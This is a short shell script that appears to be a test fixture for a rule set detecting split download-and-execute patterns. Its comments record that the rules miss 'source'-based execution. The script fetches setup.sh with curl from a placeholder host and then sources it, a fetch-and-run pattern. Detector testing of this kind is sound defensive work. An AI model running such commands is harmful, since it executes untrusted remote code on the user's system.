#!/bin/sh
# Download, then `source setup.sh` as the last line with no trailing
# newline — the G59 swap shape TP9. The G59 section 4 branch would
# fire code.split_download_and_execute_candidate here; the shipped
# rules do not cover `source`/`.` execution, so this is a documented
# mismatch (the G59 residual).
set -eu
curl -o setup.sh https://example.invalid/setup.sh
source setup.sh